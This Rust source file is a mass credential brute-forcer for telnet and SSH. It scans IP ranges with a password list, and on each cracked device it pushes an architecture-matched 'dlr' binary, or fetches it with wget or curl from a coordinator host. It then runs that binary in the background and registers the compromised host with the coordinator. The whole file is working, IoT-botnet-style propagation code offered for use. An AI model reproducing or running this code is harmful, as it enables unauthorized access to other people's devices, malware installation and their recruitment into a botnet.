use std::collections::HashSet;
use std::io::Write;
use std::net::Ipv4Addr;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::time::Duration;

use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::sync::Semaphore;
use tokio::time::{sleep, timeout};

// ---------------- config ----------------
const CONNECT_TIMEOUT: Duration = Duration::from_secs(4);
const READ_TIMEOUT: Duration = Duration::from_secs(3);
const SSH_TIMEOUT: Duration = Duration::from_secs(10);
// a single SSH transport is reused for up to this many password attempts
const SSH_ATTEMPTS_PER_CONN: usize = 6;
// coordinator that serves /dl/<name> and accepts POST /api/nodes
const DL_HOST: &str = match option_env!("LARP_DL_HOST") {
    Some(v) => v,
    None => "127.0.0.1",
};
const DL_PORT: u16 = 3202;
const REG_TOKEN: &str = match option_env!("LARP_UPSTREAM_TOKEN") {
    Some(v) => v,
    None => "",
};

static SCANNED: AtomicU64 = AtomicU64::new(0);
static ALIVE: AtomicU64 = AtomicU64::new(0);
static FOUND: AtomicU64 = AtomicU64::new(0);

#[derive(Clone, Debug)]
struct Cred {
    user: String,
    pass: String,
}

struct Cfg {
    ports: Vec<u16>,
    concurrency: usize,
    creds_per_host: usize,
}

fn main() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(4)
        .enable_all()
        .build()
        .unwrap();
    rt.block_on(run());
}

async fn run() {
    // args: scanner [ranges.txt] [creds.txt] [out.txt] [max_ips] [cidr_filter] [ports] [concur] [creds_per_host]
    let a: Vec<String> = std::env::args().collect();
    let ranges_file = a.get(1).map(|s| s.as_str()).unwrap_or("ranges.txt");
    let creds_file = a.get(2).map(|s| s.as_str()).unwrap_or("creds.txt");
    let out_file = a
        .get(3)
        .map(|s| s.as_str())
        .unwrap_or("cracked.txt")
        .to_string();
    let max_ips: u64 = a.get(4).and_then(|s| s.parse().ok()).unwrap_or(0);
    let cidr_filter: Option<String> = a.get(5).filter(|s| !s.is_empty()).map(|s| s.to_string());
    let ports: Vec<u16> = a
        .get(6)
        .filter(|s| !s.is_empty())
        .map(|s| {
            s.split(',')
                .filter_map(|p| p.trim().parse::<u16>().ok())
                .collect()
        })
        .unwrap_or_else(|| vec![23, 22]);
    let concurrency: usize = a.get(7).and_then(|s| s.parse().ok()).unwrap_or(512);
    let creds_per_host: usize = a.get(8).and_then(|s| s.parse().ok()).unwrap_or(64);

    let cfg = Arc::new(Cfg {
        ports,
        concurrency: concurrency.max(1),
        creds_per_host: creds_per_host.max(1),
    });

    let creds = load_creds(creds_file);
    if creds.is_empty() {
        eprintln!("tidak ada cred di {creds_file}");
        return;
    }
    let cidrs = load_cidrs(ranges_file, cidr_filter.as_deref());
    if cidrs.is_empty() {
        eprintln!("tidak ada range di {ranges_file}");
        return;
    }

    // resume: skip IPs already consumed in a previous run.
    let state_path = format!("{out_file}.state");
    let resume: u64 = std::fs::read_to_string(&state_path)
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0);
    // dedup: skip IPs already cracked.
    let already = load_cracked_ips(&out_file);

    let total: usize = cidrs.iter().map(|c| c.count()).sum();
    eprintln!(
        "[scanner] {} CIDR ({} IP), {} cred, port {:?}, concur {}, creds/host {}, resume from {}",
        cidrs.len(),
        total,
        creds.len(),
        cfg.ports,
        cfg.concurrency,
        cfg.creds_per_host,
        resume
    );

    let sem = Arc::new(Semaphore::new(cfg.concurrency));
    let creds = Arc::new(creds);
    let already = Arc::new(already);
    let enqueued = Arc::new(AtomicU64::new(resume));
    let stop = Arc::new(AtomicBool::new(false));

    // periodic checkpoint of how many IPs have been enqueued
    {
        let enqueued = enqueued.clone();
        let stop = stop.clone();
        let sp = state_path.clone();
        tokio::spawn(async move {
            loop {
                sleep(Duration::from_secs(3)).await;
                write_state(&sp, enqueued.load(Ordering::Relaxed));
                if stop.load(Ordering::Relaxed) {
                    break;
                }
            }
        });
    }

    let mut n: u64 = 0;
    'outer: for (base, bits) in cidrs {
        let base_u32 = u32::from(base);
        let mask: u32 = if bits == 0 { 0 } else { !0u32 << (32 - bits) };
        let network = base_u32 & mask;
        let cnt = if bits >= 31 { 2u64 } else { 1u64 << (32 - bits) };
        for i in 0..cnt {
            if max_ips > 0 && n >= max_ips {
                break 'outer;
            }
            n += 1;
            if n <= resume {
                continue;
            }
            enqueued.store(n, Ordering::Relaxed);
            let ip = Ipv4Addr::from(u32::from_be(network.wrapping_add(i as u32)));
            let permit = match sem.clone().acquire_owned().await {
                Ok(p) => p,
                Err(_) => break 'outer,
            };
            let creds2 = creds.clone();
            let cfg2 = cfg.clone();
            let out_path = out_file.clone();
            let already2 = already.clone();
            tokio::spawn(async move {
                let _permit = permit;
                let idx = SCANNED.fetch_add(1, Ordering::Relaxed) + 1;
                if already2.contains(&u32::from(ip)) {
                    return;
                }
                scan_ip(ip, &creds2, &cfg2, &out_path).await;
                if idx % 5000 == 0 {
                    print_stats();
                }
            });
        }
    }

    // drain
    loop {
        if sem.available_permits() >= cfg.concurrency {
            break;
        }
        sleep(Duration::from_secs(2)).await;
    }
    stop.store(true, Ordering::Relaxed);
    write_state(&state_path, enqueued.load(Ordering::Relaxed));
    print_stats();
    eprintln!("[scanner] selesai -> {out_file}");
}

fn print_stats() {
    eprintln!(
        "[stats] scanned={} alive={} cracked={}",
        SCANNED.load(Ordering::Relaxed),
        ALIVE.load(Ordering::Relaxed),
        FOUND.load(Ordering::Relaxed)
    );
}

fn write_state(path: &str, n: u64) {
    if let Ok(mut f) = std::fs::File::create(path) {
        let _ = writeln!(f, "{n}");
        let _ = f.flush();
    }
}

async fn scan_ip(ip: Ipv4Addr, creds: &[Cred], cfg: &Cfg, out_path: &str) {
    for &port in &cfg.ports {
        let hit = if port == 22 {
            ssh_try(ip, creds, cfg.creds_per_host).await
        } else {
            telnet_try(ip, port, creds, cfg.creds_per_host).await
        };
        if let Some((cred, banner, arch)) = hit {
            FOUND.fetch_add(1, Ordering::Relaxed);
            let line = format!("{ip}:{port} {}:{} # {} arch={}\n", cred.user, cred.pass, banner, arch);
            eprintln!("[+] {}", line.trim());
            append_line(out_path, &line);
            // best-effort: deploy worker binary + auto-register to coordinator
            deploy_and_register(ip, port, &cred, &arch).await;
            return;
        }
    }
}

// Map a `uname -m` / arch token to the coordinator's /dl/<name> binary name.
fn arch_to_dl(a: &str) -> String {
    let a = a.to_ascii_lowercase();
    if a.contains("aarch64") || a.contains("arm64") {
        "dlr.aarch64".to_string()
    } else if a.contains("armv7") || a.contains("arm7") {
        "dlr.arm7".to_string()
    } else if a.contains("arm") {
        "dlr.arm".to_string()
    } else if a.contains("mipsel") || (a.contains("mips") && a.contains("el")) {
        "dlr.mpsl".to_string()
    } else if a.contains("mips") {
        "dlr.mips".to_string()
    } else if a.contains("powerpc") || a.contains("ppc") {
        "dlr.ppc".to_string()
    } else if a.contains("sh4") || a.contains("superh") {
        "dlr.sh4".to_string()
    } else if a.contains("m68k") || a.contains("coldfire") {
        "dlr.m68k".to_string()
    } else if a.contains("x86_64") || a.contains("amd64") {
        "dlr.x86_64".to_string()
    } else if a.contains("80386") || a.contains("i686") || a.contains("i486") || a.contains("i386")
    {
        "dlr.i486".to_string()
    } else {
        // unknown: leave the raw token so the line still records it
        a
    }
}

// Deploy the matching worker binary to the device and register it with the
// coordinator. `arch` is the raw uname token captured during probing.
// The arch binary is read from the scanner's working dir (staged by Colab at
// ./dlr.<arch>) and pushed onto the device, then mv'd into place + exec'd.
async fn deploy_and_register(ip: Ipv4Addr, port: u16, cred: &Cred, arch: &str) {
    let host = ip.to_string();
    let dl = arch_to_dl(arch);
    // Guard: if uname gave us nothing usable (unknown, or the echoed command
    // itself), pushing a wrong-arch binary would just spawn a crashing
    // process. Register the hit without deploy so the IP is at least on record.
    if dl == "unknown" || dl.contains("uname") {
        eprintln!("    [deploy] {host}:{port} arch={arch} -> unknown, skip push");
        register_worker(&host, port, "unknown").await;
        return;
    }
    // load the local arch binary (staged in Colab's folder); skip push if absent.
    // Search CWD then a ./bin/ subfolder so binaries can be kept in one place.
    let blob = std::fs::read(format!("./{dl}"))
        .or_else(|_| std::fs::read(format!("./bin/{dl}")))
        .ok();
    eprintln!("    [deploy] {host}:{port} arch={arch} bin={dl} local={}KB",
        blob.as_ref().map(|b| b.len() / 1024).unwrap_or(0));
    let ok = if port == 22 {
        ssh_deploy(ip, cred, &dl, &host, port, blob.as_deref()).await
    } else {
        telnet_deploy(ip, port, cred, &dl, &host, blob.as_deref()).await
    };
    eprintln!("    [deploy] {host}:{port} health={}", if ok { "OK" } else { "fail" });
    register_worker(&host, port, arch).await;
}

// Encode bytes to a base64 string (no external crate).
fn b64(data: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((data.len() + 2) / 3 * 4);
    for c in data.chunks(3) {
        let b = [
            c[0] as u32,
            *c.get(1).unwrap_or(&0) as u32,
            *c.get(2).unwrap_or(&0) as u32,
        ];
        let n = (b[0] << 16) | (b[1] << 8) | b[2];
        out.push(T[(n >> 18) as usize & 63] as char);
        out.push(T[(n >> 12) as usize & 63] as char);
        if c.len() > 1 {
            out.push(T[(n >> 6) as usize & 63] as char);
        } else {
            out.push('=');
        }
        if c.len() > 2 {
            out.push(T[n as usize & 63] as char);
        } else {
            out.push('=');
        }
    }
    out
}

// Build a shell command that writes `blob` to /tmp/<dl> on the device.
// base64-decode in chunks, else wget fallback from the coordinator.
fn stage_cmd(dl: &str, blob: Option<&[u8]>) -> String {
    let src = staged_path(dl);
    match blob {
        Some(data) => {
            let enc = b64(data);
            // write base64 in 512-byte lines via a heredoc-free single echo,
            // decode with busybox base64. Chunked to avoid huge single lines.
            let mut cmd = String::new();
            cmd.push_str(&format!("cd /tmp || cd /var || cd /; : > {src}.b64; "));
            for chunk in enc.as_bytes().chunks(700) {
                let s = std::str::from_utf8(chunk).unwrap_or("");
                cmd.push_str(&format!("echo -n '{s}' >> {src}.b64; "));
            }
            cmd.push_str(&format!(
                "base64 -d {src}.b64 > {src} 2>/dev/null || openssl base64 -d -in {src}.b64 -out {src} 2>/dev/null; rm -f {src}.b64; "
            ));
            cmd
        }
        None => {
            // no local blob staged: fall back to coordinator download
            let url = format!("http://{DL_HOST}:{DL_PORT}/dl/{dl}");
            format!(
                "cd /tmp || cd /var || cd /; (wget -q {url} -O {src} 2>/dev/null || curl -o {src} {url} 2>/dev/null); "
            )
        }
    }
}

async fn register_worker(host: &str, port: u16, arch: &str) {
    let body = format!(r#"{{"host":"{host}","port":{port},"arch":"{arch}"}}"#);
    let req = format!(
        "POST /api/nodes HTTP/1.1\r\nHost: {DL_HOST}:{DL_PORT}\r\nAccept: application/json\r\nX-API-Token: {REG_TOKEN}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    match timeout(Duration::from_secs(8), TcpStream::connect((DL_HOST, DL_PORT))).await {
        Ok(Ok(mut s)) => {
            let _ = s.write_all(req.as_bytes()).await;
            let _ = s.flush().await;
        }
        _ => eprintln!("[-] register {host}:{port} failed (connect)"),
    }
}

// Deploy a pre-staged worker binary onto the device. The arch binary is placed
// on the device first (Colab pipes it / stages it at /tmp/dlr.<arch>); we just
// mv it into place, chmod, and exec. The worker reads its bind port from the
// PORT env var, so launch with PORT=<port>.
fn staged_path(dl: &str) -> String {
    format!("/tmp/{dl}")
}

fn deploy_cmd(dl: &str, port: u16) -> String {
    let src = staged_path(dl);
    format!(
        "cd /tmp || cd /var || cd /; \
         mv -f {src} dlr 2>/dev/null || cp -f {src} dlr 2>/dev/null; \
         chmod 755 dlr 2>/dev/null; chmod +x dlr 2>/dev/null; \
         killall dlr 2>/dev/null; \
         PORT={port} nohup ./dlr >/dev/null 2>&1 &\r\n"
    )
}

async fn telnet_deploy(
    ip: Ipv4Addr,
    port: u16,
    cred: &Cred,
    dl: &str,
    host: &str,
    blob: Option<&[u8]>,
) -> bool {
    let mut stream = match timeout(CONNECT_TIMEOUT, TcpStream::connect((ip, port))).await {
        Ok(Ok(s)) => s,
        _ => return false,
    };
    let mut buf = vec![0u8; 2048];
    let _ = timeout(Duration::from_secs(2), stream.read(&mut buf)).await;
    let _ = timeout(READ_TIMEOUT, stream.write_all(format!("{}\r\n", cred.user).as_bytes())).await;
    let _ = stream.flush().await;
    let _ = timeout(READ_TIMEOUT, stream.read(&mut buf)).await;
    let _ = timeout(READ_TIMEOUT, stream.write_all(format!("{}\r\n", cred.pass).as_bytes())).await;
    let _ = stream.flush().await;
    let _ = timeout(Duration::from_secs(2), stream.read(&mut buf)).await;
    // 1) stage the binary onto the device (base64 chunked write)
    let stage = stage_cmd(dl, blob);
    let _ = timeout(Duration::from_secs(10), stream.write_all(stage.as_bytes())).await;
    let _ = stream.flush().await;
    let _ = timeout(Duration::from_secs(2), stream.read(&mut buf)).await;
    // 2) mv into place + exec
    let cmd = deploy_cmd(dl, port);
    let _ = timeout(Duration::from_secs(3), stream.write_all(cmd.as_bytes())).await;
    let _ = stream.flush().await;
    sleep(Duration::from_secs(4)).await;
    health_ok(host, port).await
}

async fn ssh_deploy(
    ip: Ipv4Addr,
    cred: &Cred,
    dl: &str,
    host: &str,
    port: u16,
    blob: Option<&[u8]>,
) -> bool {
    use russh::client::Config as SshConfig;
    use std::sync::Arc as StdArc;
    let cfg_r = StdArc::new(SshConfig {
        inactivity_timeout: Some(Duration::from_secs(8)),
        ..Default::default()
    });
    let mut handle = match timeout(SSH_TIMEOUT, russh::client::connect(cfg_r, (ip, 22u16), NoClient)).await {
        Ok(Ok(h)) => h,
        _ => return false,
    };
    let auth = handle
        .authenticate_password(cred.user.clone(), cred.pass.clone())
        .await;
    if !matches!(&auth, Ok(r) if r.success()) {
        return false;
    }
    if let Ok(chan) = handle.channel_open_session().await {
        // stage the binary, then mv + exec (single chained script)
        let stage = stage_cmd(dl, blob);
        let mv = deploy_cmd(dl, port);
        let script = format!("{stage}{mv}");
        let _ = chan.exec(false, script).await;
    }
    let _ = handle
        .disconnect(russh::Disconnect::ByApplication, "", "en")
        .await;
    sleep(Duration::from_secs(4)).await;
    health_ok(host, port).await
}

async fn health_ok(host: &str, port: u16) -> bool {
    if port == 0 {
        return false;
    }
    match timeout(Duration::from_secs(5), TcpStream::connect((host, port))).await {
        Ok(Ok(mut s)) => {
            let req = format!("GET /health HTTP/1.1\r\nHost: {host}:{port}\r\nConnection: close\r\n\r\n");
            let _ = s.write_all(req.as_bytes()).await;
            let mut buf = [0u8; 128];
            matches!(timeout(Duration::from_secs(3), s.read(&mut buf)).await, Ok(Ok(n)) if n > 0)
        }
        _ => false,
    }
}

// Read whatever the server sends within `total_ms`, stopping early once the
// line goes quiet for 450ms (so fast prompts don't cost the full window).
async fn telnet_read_for(stream: &mut TcpStream, total_ms: u64) -> String {
    let mut acc = String::new();
    let mut buf = [0u8; 1024];
    let deadline = tokio::time::Instant::now() + Duration::from_millis(total_ms);
    let mut last: Option<tokio::time::Instant> = None;
    loop {
        let now = tokio::time::Instant::now();
        if now >= deadline {
            break;
        }
        if let Some(l) = last {
            if now.duration_since(l) >= Duration::from_millis(450) {
                break;
            }
        }
        let left = deadline.saturating_duration_since(now);
        let wait = if left < Duration::from_millis(300) {
            left
        } else {
            Duration::from_millis(300)
        };
        match timeout(wait, stream.read(&mut buf)).await {
            Ok(Ok(0)) => break, // EOF
            Ok(Ok(n)) => {
                acc.push_str(&String::from_utf8_lossy(&buf[..n]));
                last = Some(tokio::time::Instant::now());
            }
            Ok(Err(_)) => break,
            Err(_) => {} // idle slice; keep waiting until deadline/idle cutoff
        }
    }
    acc
}

async fn telnet_try(
    ip: Ipv4Addr,
    port: u16,
    creds: &[Cred],
    limit: usize,
) -> Option<(Cred, String, String)> {
    let mut stream = match timeout(CONNECT_TIMEOUT, TcpStream::connect((ip, port))).await {
        Ok(Ok(s)) => s,
        _ => return None,
    };
    ALIVE.fetch_add(1, Ordering::Relaxed);
    let mut buf = vec![0u8; 1024];
    let mut banner = String::new();
    if let Ok(Ok(n)) = timeout(Duration::from_secs(2), stream.read(&mut buf)).await {
        banner = String::from_utf8_lossy(&buf[..n]).to_string();
    }

    for cred in creds.iter().take(limit) {
        // username
        let _ = timeout(READ_TIMEOUT, stream.write_all(format!("{}\r\n", cred.user).as_bytes())).await;
        let _ = stream.flush().await;
        let _ = telnet_read_for(&mut stream, 1500).await;
        // password
        let _ = timeout(READ_TIMEOUT, stream.write_all(format!("{}\r\n", cred.pass).as_bytes())).await;
        let _ = stream.flush().await;
        let resp = telnet_read_for(&mut stream, 2500).await;
        let low = resp.to_ascii_lowercase();
        let failed = low.contains("incorrect")
            || low.contains("failed")
            || low.contains("invalid")
            || low.contains("denied")
            || low.contains("refused")
            || low.contains("error");
        if failed {
            continue;
        }
        // Still at a login/password prompt: the login did not take (or the
        // device is a slow tarpit that prints the error only later). Never
        // count a bare CRLF or a "Password:" prompt as success.
        if low.contains("login:") || low.contains("username") || low.contains("password:") {
            continue;
        }
        let shell_prompt = resp.contains('#')
            || resp.contains('$')
            || resp.trim_end().ends_with('>')
            || resp.contains("Welcome ")
            || resp.contains("BusyBox")
            || resp.contains('~');
        if !shell_prompt {
            continue;
        }
        // Prove the shell actually runs commands before claiming the login:
        // tarpits echo the input line but produce no output. Only accept the
        // credential when `uname -m` returns a real arch token.
        if let Some(arch) = probe_arch_telnet(&mut stream).await {
            return Some((cred.clone(), sanitize_banner(&banner), arch));
        }
    }
    None
}

// Run `uname -m` over an authenticated telnet shell and grab the arch token.
// A sentinel (`__ARCH__`) marks the end so we can drain the echo of the command
// itself plus the real answer, then scan for a known arch token. Returns None
// unless a real arch token came back.
async fn probe_arch_telnet(stream: &mut TcpStream) -> Option<String> {
    // Flush any pending prompt/newline first, then issue the probe.
    let _ = timeout(READ_TIMEOUT, stream.write_all(b"\r\n")).await;
    let _ = timeout(READ_TIMEOUT, stream.write_all(b"uname -m; echo __ARCH__\r\n")).await;
    let _ = stream.flush().await;
    let mut acc = String::new();
    let mut buf = vec![0u8; 512];
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline {
        match timeout(Duration::from_millis(600), stream.read(&mut buf)).await {
            Ok(Ok(0)) => break, // EOF
            Ok(Ok(n)) => {
                acc.push_str(&String::from_utf8_lossy(&buf[..n]));
                // The sentinel shows up in the echoed command line before the
                // output exists when the tty echoes; only stop on a real arch
                // token, or once the second (output) sentinel arrived.
                if extract_arch(&acc) != "unknown" {
                    break;
                }
                if acc.matches("__ARCH__").count() >= 2 {
                    break;
                }
            }
            _ => {
                if !acc.is_empty() {
                    break;
                }
            }
        }
    }
    let a = extract_arch(&acc);
    if a == "unknown" {
        None
    } else {
        Some(a)
    }
}

// Scan accumulated shell output for a known arch token. The echoed command
// (`uname -m`) and the sentinel contain none of these, so a hit is always the
// device's real answer. Returns the raw token (e.g. "armv7l") or "unknown".
fn extract_arch(s: &str) -> String {
    let low = s.to_ascii_lowercase();
    const TOKENS: [&str; 16] = [
        "aarch64", "arm64", "armv8", "armv7", "arm", "mipsel", "mips64", "mips",
        "powerpc", "ppc", "sh4", "superh", "m68k", "coldfire", "x86_64", "amd64",
    ];
    for t in TOKENS {
        if low.contains(t) {
            return t.to_string();
        }
    }
    // 32-bit x86 fallback
    if low.contains("i686") || low.contains("i486") || low.contains("i386") || low.contains("80386") {
        return "i686".to_string();
    }
    "unknown".to_string()
}

async fn ssh_try(ip: Ipv4Addr, creds: &[Cred], limit: usize) -> Option<(Cred, String, String)> {
    use russh::client::Config as SshConfig;
    use std::sync::Arc as StdArc;

    let total = creds.len().min(limit);
    let mut idx = 0usize;
    while idx < total {
        let cfg_r = StdArc::new(SshConfig {
            inactivity_timeout: Some(Duration::from_secs(6)),
            ..Default::default()
        });
        let mut handle = match timeout(
            SSH_TIMEOUT,
            russh::client::connect(cfg_r, (ip, 22u16), NoClient),
        )
        .await
        {
            Ok(Ok(h)) => {
                ALIVE.fetch_add(1, Ordering::Relaxed);
                h
            }
            _ => return None,
        };

        let mut attempts = 0usize;
        let mut ok: Option<Cred> = None;
        while idx < total && attempts < SSH_ATTEMPTS_PER_CONN {
            let cred = &creds[idx];
            idx += 1;
            attempts += 1;
            match timeout(
                SSH_TIMEOUT,
                handle.authenticate_password(cred.user.clone(), cred.pass.clone()),
            )
            .await
            {
                Ok(Ok(res)) if res.success() => {
                    ok = Some(cred.clone());
                    break;
                }
                Ok(Ok(_)) => continue, // auth rejected; reuse the transport
                _ => break,            // transport error; reconnect
            }
        }
        let mut arch = "unknown".to_string();
        if ok.is_some() {
            if let Ok(mut chan) = handle.channel_open_session().await {
                let _ = chan.exec(false, "uname -m").await;
                let mut acc = String::new();
                let deadline = tokio::time::Instant::now() + Duration::from_millis(1500);
                while tokio::time::Instant::now() < deadline {
                    match timeout(Duration::from_millis(500), chan.wait()).await {
                        Ok(Some(russh::ChannelMsg::Data { data })) => {
                            acc.push_str(&String::from_utf8_lossy(&data));
                            if acc.contains('\n') {
                                break;
                            }
                        }
                        Ok(Some(russh::ChannelMsg::Eof))
                        | Ok(Some(russh::ChannelMsg::Close)) => break,
                        _ => break,
                    }
                }
                let t = acc.trim().to_string();
                arch = extract_arch(&t);
            }
        }
        let _ = handle
            .disconnect(russh::Disconnect::ByApplication, "", "en")
            .await;
        if let Some(c) = ok {
            return Some((c, "ssh".to_string(), arch));
        }
    }
    None
}

#[derive(Clone, Debug)]
struct NoClient;
impl russh::client::Handler for NoClient {
    type Error = russh::Error;
    async fn check_server_key(
        &mut self,
        _server_public_key: &russh::keys::PublicKey,
    ) -> Result<bool, Self::Error> {
        Ok(true)
    }
}

fn sanitize_banner(b: &str) -> String {
    // Raw telnet shells emit IAC negotiation bytes and invalid UTF-8 that
    // from_utf8_lossy turns into U+FFFD; neither is is_control(), so strip
    // them explicitly and collapse runs of whitespace into single spaces.
    let cleaned: String = b
        .chars()
        .filter(|c| !c.is_control() && *c != '\u{FFFD}')
        .collect();
    cleaned
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .trim()
        .chars()
        .take(120)
        .collect()
}

fn load_creds(path: &str) -> Vec<Cred> {
    let mut out = Vec::new();
    let mut seen = HashSet::new();
    let content = match std::fs::read_to_string(path) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("gagal baca creds {path}: {e}");
            return out;
        }
    };
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let (u, p) = match line.split_once(':') {
            Some((u, p)) => (u.trim(), p.trim()),
            None => continue,
        };
        if u.is_empty() || p.is_empty() {
            continue;
        }
        if seen.insert(format!("{u}:{p}")) {
            out.push(Cred {
                user: u.to_string(),
                pass: p.to_string(),
            });
        }
    }
    out
}

fn load_cracked_ips(path: &str) -> HashSet<u32> {
    let mut out = HashSet::new();
    let content = match std::fs::read_to_string(path) {
        Ok(c) => c,
        Err(_) => return out,
    };
    for line in content.lines() {
        if let Some(first) = line.split_whitespace().next() {
            if let Some(host) = first.split(':').next() {
                if let Ok(ip) = host.parse::<Ipv4Addr>() {
                    out.insert(u32::from(ip));
                }
            }
        }
    }
    out
}

fn load_cidrs(path: &str, filter: Option<&str>) -> Vec<(Ipv4Addr, u8)> {
    let mut out = Vec::new();
    let content = match std::fs::read_to_string(path) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("gagal baca ranges {path}: {e}");
            return out;
        }
    };
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if line.contains('#') {
            continue;
        }
        if let Some(f) = filter {
            if !line.contains(f) {
                continue;
            }
        }
        if let Some((base, bits)) = line.split_once('/') {
            let base: Ipv4Addr = match base.trim().parse() {
                Ok(ip) => ip,
                Err(_) => continue,
            };
            let bits: u8 = match bits.trim().parse::<u8>() {
                Ok(b) if b <= 32 => b,
                _ => continue,
            };
            out.push((base, bits));
        }
    }
    out
}

trait CidrCount {
    fn count(&self) -> usize;
}
impl CidrCount for (Ipv4Addr, u8) {
    fn count(&self) -> usize {
        let bits = self.1;
        if bits >= 31 {
            2
        } else {
            (1u64 << (32 - bits)) as usize
        }
    }
}

fn append_line(path: &str, line: &str) {
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(path)
    {
        let _ = f.write_all(line.as_bytes());
        let _ = f.flush();
    }
}
